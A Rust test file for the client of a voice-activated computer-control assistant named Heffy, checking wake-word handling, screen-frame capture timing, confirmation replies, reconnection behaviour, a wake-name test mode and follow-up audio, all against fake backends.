    wait_for(&h.rx, |e| matches!(e, SessionEvent::WakeState(_)));
    (h, brain)
}

/// A capture that writes down what it is asked for, in order.
struct NotingCapture {
    inner: fakes::FakeCapture,
    asked: std::sync::Arc<std::sync::Mutex<Vec<&'static str>>>,
}

impl heffy_client_core::backend::Capture for NotingCapture {
    fn prepare(&mut self, _plan: &heffy_client_core::privacy::CapturePlan) {
        self.asked.lock().unwrap().push("prepare");
    }
    fn displays(&self) -> Vec<DisplayInfo> {
        self.inner.displays()
    }
    fn display_bounds(&self, display: u32) -> Option<[f64; 4]> {
        self.inner.display_bounds(display)
    }
    fn windows(&self) -> Vec<heffy_client_core::privacy::WindowInfo> {
        self.inner.windows()
    }
    fn grab(
        &mut self,
        display: u32,
        plan: &heffy_client_core::privacy::CapturePlan,
    ) -> Result<heffy_client_core::backend::Frame, String> {
        self.asked.lock().unwrap().push("grab");
        self.inner.grab(display, plan)
    }
}

/// The frame of a request gets ready while the person still speaks, after
/// the name and with the keys down, again and again until they are done.
/// Nobody speaking: nothing is prepared, and nothing is captured either way
/// before the request is over.
#[test]
fn the_frame_gets_ready_while_the_person_speaks() {
    let asked = std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
    let log = asked.clone();
    let (h, mut brain) = wake_driver(move || {
        Box::new(NotingCapture {
            inner: fakes::FakeCapture::new(),
            asked: log,
        })
    });
    let take = || std::mem::take(&mut *asked.lock().unwrap());
    std::thread::sleep(Duration::from_millis(600));
    assert_eq!(take(), Vec::<&str>::new(), "nobody speaks");

    brain.say("wake.detected", json!({"word": "Heffy", "at": 1.0}));
    std::thread::sleep(Duration::from_millis(1000));
    let seen = take();
    assert!((2..=3).contains(&seen.len()), "{seen:?}");
    assert!(seen.iter().all(|a| *a == "prepare"), "{seen:?}");
    brain.say("wake.ended", json!({"heard": true}));
    wait_for(&h.rx, |e| matches!(e, SessionEvent::WakeEnded(_)));
    h.send(Inbound::WakeSound(Sound::Silent));
    brain.until("media.frame.meta");
    std::thread::sleep(Duration::from_millis(600));
    assert_eq!(take(), ["grab"], "the person is done: one frame, nothing more");

    h.send(Inbound::TalkStart);
    std::thread::sleep(Duration::from_millis(200));
    assert_eq!(take(), ["prepare"], "the keys are down, no sound yet");
    h.send(Inbound::Audio(vec![1; 960].into()));
    brain.until("media.frame.meta");
    assert_eq!(take().first(), Some(&"grab"), "the frame of its start");
    h.send(Inbound::AudioEnd { pointer: None });
    brain.until("input.audio.end");
    let _ = take();
    std::thread::sleep(Duration::from_millis(600));
    assert_eq!(take(), Vec::<&str>::new(), "the keys are up");
    h.shutdown();
}

/// A shortcut or an `open` needs no picture: a command the brain sends right
/// after the words runs first, and the frame after it shows what it did.
/// Words that start nothing get their frame as ever.
#[test]
fn a_command_of_the_words_runs_before_a_frame_is_taken() {
    let backends = || fakes::backends(None).0;
    let opts = DriverOptions {
        frame_after_words: Duration::from_secs(2),
        ..DriverOptions::default()
    };
    let (h, mut brain) = wake_driver_with(backends, opts);
    let words = |brain: &mut Brain| {
        brain.say("wake.detected", json!({"word": "Heffy", "at": 1.0}));
        brain.say("wake.ended", json!({"heard": true}));
        wait_for(&h.rx, |e| matches!(e, SessionEvent::WakeEnded(_)));
        h.send(Inbound::WakeSound(Sound::Silent));
        brain.until("wake.sound");
        Instant::now()
    };
    let heard = words(&mut brain);
    let seen = sent_within(&mut brain, Duration::from_secs(10), "media.frame.meta");
    assert_eq!(kinds(&seen), ["media", "media.frame.meta"], "{seen:?}");
    assert!(heard.elapsed() >= Duration::from_millis(1900), "not before its time");

    std::thread::sleep(Duration::from_millis(1100)); // the wake rate limit
    let heard = words(&mut brain);
    brain.say(
        "task.updated",
        json!({"task_id": 1, "state": "active", "title": "new tab"}),
    );
    brain.say(
        "computer.commands",
        json!({"cmds": [{"cmd_id": "c1", "line": "press control+t", "frame_seq": 1, "mode": "dry-run"}]}),
    );
    let seen = sent_within(&mut brain, Duration::from_secs(10), "media.frame.meta");
    assert_eq!(
        kinds(&seen),
        ["computer.command.results", "media", "media.frame.meta"],
        "neither the words' own frame nor the heartbeat of the task comes first: {seen:?}"
    );
    assert_eq!(seen[0].1["results"][0]["ok"], json!(true));
    assert!(
        heard.elapsed() < Duration::from_millis(1900),
        "the frame after the command is the frame of the words"
    );
    h.shutdown();
}

/// The words mean the app in front now, and the person may have changed it
/// by hand since the last command: the brain hears of it while the
/// conversation is open, without a task, and not after it.
#[test]
fn the_app_in_front_is_known_while_the_conversation_is_open() {
    use heffy_client_core::backend::{Accessibility, AxAction, Focused};
    use heffy_client_core::privacy::{AxNode, TargetBinding};
    use std::sync::atomic::{AtomicU32, Ordering};
    /// Another program has the keyboard at every look.
    struct Moving(std::sync::Arc<AtomicU32>);
    impl Accessibility for Moving {
        fn tree(&mut self, _: TargetBinding, _: [f64; 4], _: [u32; 2]) -> Result<Vec<AxNode>, String> {
            Ok(Vec::new())
        }
        fn act(&mut self, _: TargetBinding, _: &AxElement, _: &AxAction) -> Result<&'static str, String> {
            Err("nothing to act on".into())
        }
        fn focused(&mut self, _: Option<TargetBinding>) -> Option<Focused> {
            let n = self.0.fetch_add(1, Ordering::SeqCst);
            Some(Focused {
                role: "field".into(),
                title: String::new(),
                context: None,
                program: Some(format!("program{n}.exe")),
                page: None,
                named_by: None,
            })
        }
    }
    let looks = std::sync::Arc::new(AtomicU32::new(0));
    let ax = looks.clone();
    let backends = move || {
        let mut b = fakes::backends(None).0;
        b.ax = Box::new(Moving(ax));
        b
    };
    let (h, mut brain) = wake_driver_with(backends, DriverOptions::default());
    h.send(Inbound::ClientState {
        pointer: Point { x: 1.0, y: 1.0 },
        frontmost: None,
    });
    std::thread::sleep(Duration::from_millis(700));
    assert_eq!(looks.load(Ordering::SeqCst), 0, "nobody speaks: nothing is looked at");

    let open = json!({"open": true, "idle_s": 30, "left_s": 30, "reason": "opened"});
    brain.say("talk.state", open);
    let first = brain.until("client.state")["ax_focus"]["program"].clone();
    let second = brain.until("client.state")["ax_focus"]["program"].clone();
    assert_eq!((first, second), (json!("program0.exe"), json!("program1.exe")));

    let closed = json!({"open": false, "idle_s": 30, "left_s": 0, "reason": "silence"});
    brain.say("talk.state", closed);
    wait_for(&h.rx, |e| matches!(e, SessionEvent::TalkState(t) if !t.open));
    let seen = looks.load(Ordering::SeqCst);
    std::thread::sleep(Duration::from_millis(1100));
    assert_eq!(looks.load(Ordering::SeqCst), seen, "the conversation is over");
    h.shutdown();
}

/// What the brain gets within `wait`, client.state left out.
fn sent_within(brain: &mut Brain, wait: Duration, until: &str) -> Vec<(String, Value)> {
    let deadline = Instant::now() + wait;
    let mut seen = Vec::new();
    while Instant::now() < deadline && !seen.iter().any(|(k, _): &(String, Value)| k == until) {
        if let Some(m) = brain.0.recv(Duration::from_millis(50)).unwrap() {
            let (k, d) = Brain::decode(m);
            if k != "client.state" {
                seen.push((k, d));
            }
        }
    }
    seen
}

/// B2 re-review: the driver converts the controller's measured wall-clock
/// interval to the same client session clock as media headers, so the brain
/// can check that a silent report covers the answer audio.
#[test]
fn confirm_voice_reports_its_measured_interval_on_the_media_clock() {
    let (h, mut brain, _) = held_wake_driver(i32::MAX);
    let capture_from = Instant::now().checked_sub(Duration::from_millis(120)).unwrap();
    let capture_to = capture_from + Duration::from_millis(40);
    // Send much later than capture: the media timestamp must still be the
    // first sample's capture time, not the time the chunk left the queue.
    std::thread::sleep(Duration::from_millis(80));
    h.send(Inbound::WakeAudio(CapturedAudio::new(
        vec![1; 960],
        capture_from,
        capture_to,
    )));
    let media = sent_within(&mut brain, T, "media");
    let audio_ts = media
        .iter()
        .find(|(k, d)| k == "media" && d["kind"] == json!(2))
        .and_then(|(_, d)| d["ts"].as_f64())
        .expect("audio media timestamp");
    h.send(Inbound::ConfirmVoice {
        id: "v1".into(),
        ready: true,
        sound: Sound::Silent,
        sound_from: Some(capture_from),
        sound_to: Some(capture_to),
    });
    let seen = sent_within(&mut brain, T, "confirm.voice");
    let report = seen
        .iter()
        .find(|(k, _)| k == "confirm.voice")
        .map(|(_, d)| d)
        .expect("confirm.voice");
    let from = report["sound_from"].as_f64().expect("sound_from");
    let to = report["sound_to"].as_f64().expect("sound_to");
    assert!(from <= to, "{report}");
    assert!(
        (audio_ts - from).abs() < 1e-6,
        "audio ts must be the first sample's capture time, not its send time: {audio_ts} vs {from}"
    );
    assert!(from <= audio_ts && audio_ts <= to, "{report} vs audio ts {audio_ts}");
    assert_eq!(report["ready"], json!(true));
    assert_eq!(report["sound"], json!("silent"));
    h.shutdown();
}

#[test]
fn unreliable_capture_audio_cannot_fall_inside_a_silent_cover() {
    let (h, mut brain, _) = held_wake_driver(i32::MAX);
    let t = Instant::now();
    h.send(Inbound::WakeAudio(CapturedAudio::with_reliability(
        vec![1; 960],
        t,
        t + Duration::from_millis(40),
        false,
    )));
    let media = sent_within(&mut brain, T, "media");
    let ts = media
        .iter()
        .find(|(k, d)| k == "media" && d["kind"] == json!(2))
        .and_then(|(_, d)| d["ts"].as_f64())
        .expect("audio media timestamp");
    assert!(
        ts >= 1.0e11,
        "unreliable audio must not fit a real silence interval: {ts}"
    );
    h.shutdown();
}

#[test]
fn the_wake_stream_never_waits_in_the_talk_key_buffer() {
    let (h, mut brain, _) = held_wake_driver(i32::MAX);
    h.send(Inbound::WakeAudio(vec![1; 960].into()));
    let seen = sent_within(&mut brain, T, "media");
    assert_eq!(kinds(&seen), ["media"]);
    assert_eq!(seen[0].1["kind"], json!(2));
    h.send(Inbound::WakeStop);
    brain.until("wake.stop");
    h.send(Inbound::WakeAudio(vec![2; 960].into()));
    assert!(sent_within(&mut brain, Duration::from_millis(150), "media").is_empty());
    h.shutdown();
}

fn kinds(seen: &[(String, Value)]) -> Vec<&str> {
    seen.iter().map(|(k, _)| k.as_str()).collect()
}

#[test]
fn a_finished_command_batch_gets_two_frames_without_waiting_for_a_tick() {
    let (h, mut brain) = held_driver(0);
    h.send(Inbound::Ask {
        text: "click here".into(),
        replay: false,
    });
    brain.until("input.text.append");
    brain.say(
        "computer.commands",
        json!({"cmds":[{"cmd_id":"c1","line":"click 640 360","frame_seq":1,"mode":"dry-run"}]}),
    );
    let result = brain.until("computer.command.results");
    assert_eq!(result["results"][0]["ok"], true);
    let start = Instant::now();
    for _ in 0..2 {
        let seen = sent_within(&mut brain, Duration::from_millis(800), "media.frame.meta");
        assert_eq!(kinds(&seen), ["media", "media.frame.meta"], "{seen:?}");
    }
    assert!(start.elapsed() < Duration::from_secs(1));
    h.shutdown();
}

/// N1 for a request heard after the name: the brain already has the
/// request, so the client cannot leave it unsent; it never lets it start on
/// an old frame instead. The sound verdict is sent before capturing, even
/// when frames are held. A yes without a frame still goes as no.
#[test]
fn a_request_after_the_name_never_starts_on_an_old_frame() {
    let (h, mut brain, held) = held_wake_driver(i32::MAX);
    brain.say("wake.detected", json!({"word": "Heffy", "at": 1.0}));
    brain.say("wake.ended", json!({"heard": true}));
    wait_for(&h.rx, |e| {
        matches!(e, SessionEvent::WakeEnded(WakeEnded { heard: true }))
    });
    // The app's silent verdict belongs to the accepted request.
    h.send(Inbound::WakeSound(Sound::Silent));
    let seen = sent_within(&mut brain, Duration::from_secs(10), "wake.sound");
    assert_eq!(kinds(&seen), ["wake.sound"], "no frame went out: {seen:?}");
    assert_eq!(
        seen[0].1,
        json!({"sound": "silent"}),
        "capture failure does not change the sound verdict"
    );
    // The question; a yes while there is still no frame is a no.
    brain.say(
        "confirm.request",
        json!({"confirm_id": "w1", "summary": "Heard: open my mail", "countdown_s": 30, "wake": true}),
    );
    wait_for(&h.rx, |e| matches!(e, SessionEvent::ConfirmAsk(a) if a.wake));
    h.send(Inbound::Resume);
    h.send(Inbound::Confirm {
        id: "w1".into(),
        ok: true,
    });
    let seen = sent_within(&mut brain, Duration::from_secs(10), "confirm.reply");
    assert_eq!(kinds(&seen), ["confirm.reply"], "{seen:?}");
    assert_eq!(seen[0].1, json!({"confirm_id": "w1", "approved": false}));
    let SessionEvent::Error { message, .. } = wait_for(
        &h.rx,
        |e| matches!(e, SessionEvent::Error { code, .. } if code == "no_frame"),
    ) else {
        unreachable!()
    };
    assert!(message.starts_with("Not sent"), "{message}");

    // Frames flow: the next request gets its frame and goes as the app says.
    held.store(0, std::sync::atomic::Ordering::SeqCst);
    std::thread::sleep(Duration::from_millis(1100));
    brain.say("wake.detected", json!({"word": "Heffy", "at": 9.0}));
    brain.say("wake.ended", json!({"heard": true}));
    wait_for(&h.rx, |e| {
        matches!(e, SessionEvent::WakeEnded(WakeEnded { heard: true }))
    });
    h.send(Inbound::WakeSound(Sound::Silent));
    // The frame the first request still looked for may go out before the report.
    assert_eq!(brain.until("wake.sound"), json!({"sound": "silent"}));
    let seen = sent_within(&mut brain, Duration::from_secs(5), "media.frame.meta");
    assert_eq!(kinds(&seen), ["media", "media.frame.meta"], "{seen:?}");

    // Any reported sound resumes the client, then gets a fresh frame.
    h.send(Inbound::Stop);
    std::thread::sleep(Duration::from_millis(1100));
    brain.say("wake.detected", json!({"word": "Heffy", "at": 17.0}));
    brain.say("wake.ended", json!({"heard": true}));
    wait_for(&h.rx, |e| {
        matches!(e, SessionEvent::WakeEnded(WakeEnded { heard: true }))
    });
    h.send(Inbound::WakeSound(Sound::Playing));
    let seen = sent_within(&mut brain, Duration::from_secs(5), "media.frame.meta");
    let at = seen
        .iter()
        .position(|(k, _)| k == "wake.sound")
        .expect("the sound report");
    assert!(
        seen[at + 1..]
            .iter()
            .any(|(k, d)| k == "media" && d["kind"] == json!(1)),
        "{seen:?}"
    );
    assert_eq!(seen[at].1, json!({"sound": "playing"}));
    h.shutdown();
}

/// B4 (fix round 1): a filler-only timeout is one terminal wake.ended
/// {heard: false} for the detection; the real client driver does not drop it
/// as "an end with no detection taken", so the app returns to listening, and
/// a second end for the same detection is ignored.
#[test]
fn a_filler_only_timeout_reaches_the_app_through_the_client_driver() {
    let (h, mut brain, _) = held_wake_driver(i32::MAX);
    brain.say("wake.detected", json!({"word": "Heffy", "at": 1.0}));
    brain.say("wake.ended", json!({"heard": false}));
    wait_for(&h.rx, |e| {
        matches!(e, SessionEvent::WakeEnded(WakeEnded { heard: false }))
    });
    brain.say("wake.ended", json!({"heard": false}));
    std::thread::sleep(Duration::from_millis(150));
    let mut extra = 0;
    while let Ok(e) = h.rx.try_recv() {
        if matches!(e, SessionEvent::WakeEnded(_)) {
            extra += 1;
        }
    }
    assert_eq!(extra, 0, "one terminal event per detection");
    // The stream keeps working for the next name.
    std::thread::sleep(Duration::from_millis(1100));
    brain.say("wake.detected", json!({"word": "Heffy", "at": 9.0}));
    wait_for(&h.rx, |e| matches!(e, SessionEvent::WakeDetected(_)));
    brain.say("wake.ended", json!({"heard": true}));
    wait_for(&h.rx, |e| {
        matches!(e, SessionEvent::WakeEnded(WakeEnded { heard: true }))
    });
    h.shutdown();
}

/// Round 2 seam (S17 x S19/S20): the app reports the sound only for a heard
/// request it accepted (its microphone open and unmuted, the person at the
/// desk). The brain still asks about one the app did not report, and a yes
/// to it while no frame was taken after the name is a no.
#[test]
fn a_yes_to_a_heard_request_the_app_did_not_report_still_needs_a_frame() {
    let (h, mut brain, held) = held_wake_driver(i32::MAX);
    brain.say("wake.detected", json!({"word": "Heffy", "at": 1.0}));
    brain.say("wake.ended", json!({"heard": true}));
    wait_for(&h.rx, |e| {
        matches!(e, SessionEvent::WakeEnded(WakeEnded { heard: true }))
    });
    // No wake.sound from the app: the brain's wait runs out and it asks.
    brain.say(
        "confirm.request",
        json!({"confirm_id": "w1", "summary": "Heard: open my mail", "countdown_s": 30, "wake": true}),
    );
    wait_for(&h.rx, |e| matches!(e, SessionEvent::ConfirmAsk(a) if a.wake));
    h.send(Inbound::Resume);
    h.send(Inbound::Confirm {
        id: "w1".into(),
        ok: true,
    });
    let seen = sent_within(&mut brain, Duration::from_secs(10), "confirm.reply");
    assert_eq!(kinds(&seen), ["confirm.reply"], "no frame went out: {seen:?}");
    assert_eq!(seen[0].1, json!({"confirm_id": "w1", "approved": false}));

    // Frames flow: the resume for the yes takes one, and the yes stands.
    held.store(0, std::sync::atomic::Ordering::SeqCst);
    std::thread::sleep(Duration::from_millis(1100));
    brain.say("wake.detected", json!({"word": "Heffy", "at": 9.0}));
    brain.say("wake.ended", json!({"heard": true}));
    wait_for(&h.rx, |e| {
        matches!(e, SessionEvent::WakeEnded(WakeEnded { heard: true }))
    });
    brain.say(
        "confirm.request",
        json!({"confirm_id": "w2", "summary": "Heard: open my mail", "countdown_s": 30, "wake": true}),
    );
    wait_for(
        &h.rx,
        |e| matches!(e, SessionEvent::ConfirmAsk(a) if a.confirm_id == "w2"),
    );
    h.send(Inbound::Resume);
    h.send(Inbound::Confirm {
        id: "w2".into(),
        ok: true,
    });
    let seen = sent_within(&mut brain, Duration::from_secs(5), "confirm.reply");
    assert_eq!(kinds(&seen), ["media", "media.frame.meta", "confirm.reply"], "{seen:?}");
    assert_eq!(seen[2].1, json!({"confirm_id": "w2", "approved": true}));
    h.shutdown();
}

/// S5 residual (AUDIT-R1 1.1.3): a listener the owner source refuses is hung
/// up on at once, not left open until the next connection replaces it.
#[test]
fn a_refused_listener_is_hung_up_on_at_once() {
    let (connect, brains) = connector();
    let opts = DriverOptions {
        owner: Some(Box::new(|_| Err("the brain's port is held by another program".into()))),
        retry_first: Duration::from_secs(5),
        retry_max: Duration::from_secs(5),
        ..Default::default()
    };
    let h = spawn_session_with(
        app_config(),
        connect,
        || Ok(fakes::backends(None).0),
        || Ok(Box::new(Vec::new)),
        opts,
    )
    .unwrap();
    let mut squatter = Brain(brains.recv_timeout(T).unwrap());
    wait_for(&h.rx, |e| matches!(e, SessionEvent::Disconnected { .. }));
    assert_eq!(squatter.0.recv(T).unwrap(), Some(Incoming::Closed));
    h.shutdown();
}

/// Merge 5 seam (N1 against S20): a request heard after the name dies with
/// the connection, and the app learns it from `Disconnected`, so it can end
/// "listening" and "thinking". The wake stream never counts as a held talk
/// key: after the reconnect the next push to talk goes out with no
/// "repeat your request".
#[test]
fn a_wake_request_ends_with_the_connection_and_leaves_the_talk_key_free() {
    let (connect, brains) = connector();
    let h = spawn_session_with(
        app_config(),
        connect,
        || Ok(fakes::backends(None).0),
        || Ok(Box::new(Vec::new)),
        DriverOptions::default(),
    )
    .unwrap();
    let mut first = Brain(brains.recv_timeout(T).unwrap());
    first.expect("session.create");
    first.say(
        "session.created",
        json!({"session": "s_1", "brain": "heffy/0.2", "wake": true}),
    );
    wait_for(&h.rx, |e| matches!(e, SessionEvent::Connected(_)));
    h.send(Inbound::WakeStart {
        words: vec!["Heffy".into()],
        sensitivity: WakeSensitivity::Normal,
        talk_idle_s: None,
    });
    first.until("wake.start");
    first.say("wake.state", json!({"on": true, "word": "Heffy"}));
    wait_for(&h.rx, |e| matches!(e, SessionEvent::WakeState(_)));
    first.say("wake.detected", json!({"word": "Heffy", "at": 1.0}));
    h.send(Inbound::WakeAudio(vec![1; 960].into()));
    assert_eq!(first.until("media")["kind"], json!(2));

    first.0.close();
    wait_for(&h.rx, |e| matches!(e, SessionEvent::Disconnected { .. }));
    // Offline, the rest of the sentence and its sound report go nowhere.
    h.send(Inbound::WakeAudio(vec![2; 960].into()));
    h.send(Inbound::WakeSound(Sound::Silent));

    let mut next = Brain(brains.recv_timeout(Duration::from_secs(3)).unwrap());
    next.expect("session.create");
    next.say(
        "session.created",
        json!({"session": "s_2", "brain": "heffy/0.2", "wake": true}),
    );
    wait_for(&h.rx, |e| matches!(e, SessionEvent::Connected(_)));
    h.send(Inbound::Audio(vec![3; 480].into()));
    h.send(Inbound::AudioEnd { pointer: None });
    let seen = sent_within(&mut next, Duration::from_secs(5), "input.audio.end");
    assert_eq!(kinds(&seen).last(), Some(&"input.audio.end"), "{seen:?}");
    let sound: Vec<_> = seen
        .iter()
        .filter(|(k, d)| k == "media" && d["kind"] == json!(2))
        .map(|(_, d)| d["len"].as_u64())
        .collect();
    assert_eq!(sound, [Some(480)], "only the new sentence's sound: {seen:?}");
    assert!(
        seen.iter().any(|(k, d)| k == "media" && d["kind"] == json!(1)),
        "it went with a frame"
    );
    assert!(
        !seen.iter().any(|(k, _)| k.starts_with("wake.")),
        "nothing of the lost wake request: {seen:?}"
    );
    while let Ok(e) = h.rx.try_recv() {
        assert!(
            !matches!(&e, SessionEvent::Error { code, .. } if code == "offline"),
            "the wake stream was taken for a held talk key"
        );
    }
    h.shutdown();
}

/// Every message the brain said so far is taken (one per pump).
fn settle(c: &mut Client<MemTransport>) {
    for _ in 0..4 {
        c.pump(Duration::from_millis(20)).unwrap();
    }
}

fn tests_of_the_name(events: &Events) -> Vec<SessionEvent> {
    take(events)
        .into_iter()
        .filter(|e| {
            matches!(
                e,
                SessionEvent::WakeTestState(_) | SessionEvent::WakeTestLevel(_) | SessionEvent::WakeTestResult(_)
            )
        })
        .collect()
}

/// "Test the name" (S20): wake.test.start goes only to a brain whose
/// session.created says wake and wake_test; the test's events count only
/// for the name this client asked about; its audio goes out only while
/// the brain says the test is on, and never after the result, a stop or
/// a lost link.
#[test]
fn the_name_test_goes_only_to_a_brain_that_offers_it_and_its_audio_only_while_on() {
    let test = WakeTestStart {
        words: vec!["Heffy".into()],
        sensitivity: Some(WakeSensitivity::Normal),
    };
    // A brain that listens for a name but does not say wake_test.
    let (mut c, mut brain, events) = app_session(app_config());
    assert!(c.start_wake_test(&test).unwrap_err().contains("cannot test the name"));
    assert!(brain.idle(), "nothing sent");
    brain.say("wake.test.state", json!({"on": true, "word": "Heffy", "seconds": 10}));
    settle(&mut c);
    c.send_wake_audio(&[1, 2, 3, 4]).unwrap();
    assert!(brain.idle(), "no test audio to a brain that was not asked");
    assert!(tests_of_the_name(&events).is_empty());

    // A brain that offers it.
    let (client_end, brain_end) = mem_pair();
    let mut brain = Brain(brain_end);
    brain.say(
        "session.created",
        json!({"session": "s_1", "brain": "heffy/0.2", "wake": true, "wake_test": true}),
    );
    let mut c = Client::new(app_config(), client_end, fakes::backends(None).0);
    let events: Events = Rc::default();
    let sink = events.clone();
    c.set_event_sink(Box::new(move |e| sink.borrow_mut().push(e)));
    c.start(Duration::from_secs(1)).unwrap();
    brain.expect("session.create");
    assert!(c.capture_once().unwrap());
    while !brain.idle() {}
    take(&events);

    // Unasked: its state, level and result are dropped, its audio stays here.
    brain.say("wake.test.state", json!({"on": true, "word": "Heffy", "seconds": 10}));
    brain.say("wake.test.level", json!({"db": -20, "open": true}));
    brain.say(
        "wake.test.result",
        json!({"heard": true, "hint": "none", "message": "Heard you.", "level_db": -20}),
    );
    settle(&mut c);
    c.send_wake_audio(&[1, 2, 3, 4]).unwrap();
    assert!(brain.idle());
    assert!(tests_of_the_name(&events).is_empty(), "nothing asked, nothing counts");

    c.start_wake_test(&test).unwrap();
    assert_eq!(
        brain.expect("wake.test.start"),
        json!({"words": ["Heffy"], "sensitivity": "normal"})
    );
    c.send_wake_audio(&[1, 2, 3, 4]).unwrap();
    assert!(brain.idle(), "no audio before the brain says on");
    // An answer for another name does not open it.
    brain.say("wake.test.state", json!({"on": true, "word": "Jarvis", "seconds": 10}));
    settle(&mut c);
    c.send_wake_audio(&[1, 2, 3, 4]).unwrap();
    assert!(brain.idle());
    assert!(tests_of_the_name(&events).is_empty());

    brain.say("wake.test.state", json!({"on": true, "word": "heffy", "seconds": 10}));
    settle(&mut c);
    let seen = tests_of_the_name(&events);
    assert!(
        matches!(&seen[..], [SessionEvent::WakeTestState(s)] if s.on),
        "{seen:?}"
    );
    c.send_wake_audio(&[1, 2, 3, 4]).unwrap();
    let m = brain.expect("media");
    assert_eq!(
        (m["kind"].as_u64(), m["len"].as_u64()),
        (Some(2), Some(4)),
        "wake audio: kind 2"
    );
    brain.say("wake.test.level", json!({"db": -31, "open": true}));
    settle(&mut c);
    assert!(matches!(&tests_of_the_name(&events)[..], [SessionEvent::WakeTestLevel(l)] if l.open));

    // The result ends the audio; nothing else comes of it.
    brain.say(
        "wake.test.result",
        json!({"heard": true, "hint": "none", "message": "Heard you.", "level_db": -12}),
    );
    settle(&mut c);
    let seen = take(&events);
    assert!(
        matches!(&seen[..], [SessionEvent::WakeTestResult(r)] if r.heard),
        "{seen:?}"
    );
    c.send_wake_audio(&[1, 2, 3, 4]).unwrap();
    assert!(brain.idle(), "no audio after the result");
    c.stop_wake_test().unwrap();
    brain.expect("wake.test.stop");

    // A stop ends it too, and a lost link forgets it.
    c.start_wake_test(&test).unwrap();
    brain.expect("wake.test.start");
    brain.say("wake.test.state", json!({"on": true, "word": "Heffy", "seconds": 10}));
    settle(&mut c);
    assert_eq!(tests_of_the_name(&events).len(), 1);
    c.stop_wake_test().unwrap();
    brain.expect("wake.test.stop");
    c.send_wake_audio(&[1, 2, 3, 4]).unwrap();
    assert!(brain.idle(), "no audio after the stop");
    brain.say("wake.test.level", json!({"db": -31, "open": true}));
    brain.say(
        "wake.test.result",
        json!({"heard": false, "hint": "say", "message": "Did not hear the name.", "level_db": -40}),
    );
    settle(&mut c);
    assert!(
        tests_of_the_name(&events).is_empty(),
        "a stopped test says nothing more"
    );

    c.start_wake_test(&test).unwrap();
    brain.expect("wake.test.start");
    brain.say("wake.test.state", json!({"on": true, "word": "Heffy", "seconds": 10}));
    settle(&mut c);
    c.link_lost();
    assert!(c.start_wake_test(&test).is_err(), "a lost link offers no test");
}

/// 026-B5 review round 2: follow-up audio is its own origin on the wire:
/// input.followup.start/end/cancel carry follow_up with the task, question
/// and recording ids, and the audio is media kind 4, never push to talk.
#[test]
fn follow_up_audio_uses_its_own_origin_binding_and_media_kind() {
    let (mut c, mut brain, _events) = app_session(app_config());
    c.start_followup(7, "q-1", "rec-1").unwrap();
    assert_eq!(
        brain.expect("input.followup.start"),
        json!({"origin": "follow_up", "task_id": 7, "question_id": "q-1", "recording_id": "rec-1"})
    );
    c.send_followup_audio_at(&CapturedAudio::from_pcm_now(vec![1; 960]))
        .unwrap();
    let (kind, data) = Brain::decode(
        brain
            .0
            .recv(Duration::from_secs(1))
            .unwrap()
            .expect("follow-up audio frame"),
    );
    assert_eq!(kind, "media");
    assert_eq!((data["kind"].as_u64(), data["len"].as_u64()), (Some(4), Some(960)));
    c.end_followup(7, "q-1", "rec-1").unwrap();
    assert_eq!(
        brain.expect("input.followup.end"),
        json!({"origin": "follow_up", "task_id": 7, "question_id": "q-1", "recording_id": "rec-1"})
    );
    c.cancel_followup(7, "q-1", "rec-1", Some("timeout")).unwrap();
    assert_eq!(
        brain.expect("input.followup.cancel"),
        json!({"origin": "follow_up", "task_id": 7, "question_id": "q-1", "recording_id": "rec-1", "reason": "timeout"})
    );
    assert!(brain.idle(), "follow-up never sends input.audio.end");
}
